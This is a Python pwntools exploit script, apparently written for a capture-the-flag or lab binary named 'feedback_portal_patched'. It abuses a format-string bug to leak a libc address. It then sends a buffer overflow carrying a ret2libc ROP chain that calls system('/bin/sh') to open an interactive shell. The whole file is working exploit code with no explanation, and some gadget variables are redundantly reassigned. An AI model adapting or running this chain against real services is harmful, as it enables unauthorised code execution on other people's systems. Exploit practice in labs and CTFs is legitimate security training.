#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./feedback_portal_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis","--"]

def conn():
    if args.REMOTE:
        return remote('localhost', 1337)
    else:
        return process(elf.path)

p = conn()

gdb.attach(p)

OFFSET_TO_RIP = 128+8
LIBC = 19+6

p.recvuntil(b"name:")
p.sendline(f"%{LIBC}$lx")
p.recvuntil(b"Hello, ")
raw_data = p.recvline().strip()
libc.address = int(raw_data,16) - 122 - libc.sym["__libc_start_call_main"]

ret_gadget = 0x000000000040101a
pop_rdi_gadget = 0x000000000010f78b

log.info("Libc address: " + hex(libc.address))

ret_gadget = 0x000000000040101a
pop_rdi_gadget = libc.address + 0x000000000010f78b
BIN_SH = next(libc.search(b"/bin/sh\x00"))

p.recvuntil(b"feedback:")
payload = flat(
    b"A"*OFFSET_TO_RIP,
    p64(ret_gadget),
    p64(pop_rdi_gadget),
    p64(BIN_SH),
    p64(libc.sym["system"])
)
p.send(payload)

p.interactive()
